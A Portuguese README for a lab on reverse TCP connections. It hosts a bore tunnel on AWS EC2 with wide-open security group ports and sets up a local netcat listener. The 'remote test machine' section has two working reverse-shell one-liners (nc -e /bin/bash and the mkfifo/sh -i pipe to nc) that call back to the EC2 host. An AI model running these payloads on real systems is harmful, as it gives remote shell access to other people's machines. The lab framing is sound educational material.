# 🌐 NAT e Túneis com bore na EC2

🧪 Laboratório de **conexão TCP reversa em ambiente controlado**, contornando NAT com:

- 🚇 **bore** hospedado em uma instância **AWS EC2** (servidor próprio)
- 🔀 **Port Forwarding** no roteador (alternativa quando há acesso administrativo)

> ⚠️ Conteúdo apenas para fins educacionais e testes em ambientes autorizados.

---

## 🧩 Problema

Quando duas máquinas estão em redes diferentes, conexões de entrada são bloqueadas pelo NAT/roteador. Este repositório documenta uma solução: hospedar o `bore server` em uma EC2 e usar o `bore local` na máquina local para expor a porta do listener.

```text
máquina remota → EC2:<PORTA_BORE> → bore server → bore client (máquina local) → localhost:<PORTA_LOCAL>
```

---

## 📁 Estrutura

- 🛠️ `scripts/` — scripts de apoio (instalação, servidor, conexão reversa via FIFO)

---

## ✅ Requisitos

- ☁️ Instância AWS EC2 (Amazon Linux 2023) com IP público (recomendado Elastic IP)
- 🔐 Security Group liberando: `22`, `7835`, `1024-65535`
- 🌐 Sub-rede pública com rota `0.0.0.0/0` → Internet Gateway
- 🚇 `bore` instalado na EC2 e na máquina local
- 🔌 `nc` (`nmap-ncat`) na EC2 para testes locais

---

## 1️⃣ Instalação do bore na EC2

```bash
uname -m
# baixar o binário correspondente à arquitetura e mover para /usr/local/bin
```

Instalar `nc` (opcional, para testes locais):
```bash
dnf install -y nmap-ncat
```
## 2️⃣ Rede na AWS

Security Group (entrada):

| Tipo              | Protocolo | Porta      | Origem    |
| ----------------- | --------- | ---------- | --------- |
| SSH               | TCP       | 22         | 0.0.0.0/0 |
| TCP personalizado | TCP       | 7835       | 0.0.0.0/0 |
| TCP personalizado | TCP       | 1024-65535 | 0.0.0.0/0 |
- Network ACL: padrão da VPC.
- Tabela de rotas: `0.0.0.0/0` → Internet Gateway.
- Sub-rede pública com atribuição automática de IP público.
- Salvar as regras do Security Group.

## 3️⃣ Uso rápido

###  Na EC2

```bash
nohup bore server > bore.log 2>&1 &
ss -tlnp | grep 7835
```

###  Na máquina local

```bash
nc -lvnp 4444
bore local 4444 --to <IP_PUBLICO_EC2>
```

###  Na máquina remota de teste

```bash
nc <IP_PUBLICO_EC2> <PORTA_BORE> -e /bin/bash
```

Ou, se o `nc` não tiver `-e`:

```bash
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <IP_PUBLICO_EC2> <PORTA_BORE> > /tmp/f
```
---

## 📚 Referências
🚇 bore (GitHub): https://github.com/ekzhang/bore

🚇 bore — releases (binários): https://github.com/ekzhang/bore/releases

☁️ Amazon EC2 — Documentação: https://docs.aws.amazon.com/ec2/

🔐 Security Groups (EC2): https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/ec2-security-groups.html

🌐 Network ACLs (VPC): https://docs.aws.amazon.com/vpc/latest/userguide/vpc-network-acls.html

🗺️ Tabelas de rotas (VPC): https://docs.aws.amazon.com/vpc/latest/userguide/VPC_Route_Tables.html

🧭 Internet Gateway (VPC): https://docs.aws.amazon.com/vpc/latest/userguide/VPC_Internet_Gateway.html

📡 IMDSv2 — Instance Metadata Service: https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html

🔌 nmap-ncat (Amazon Linux): https://docs.aws.amazon.com/linux/al2023/ug/

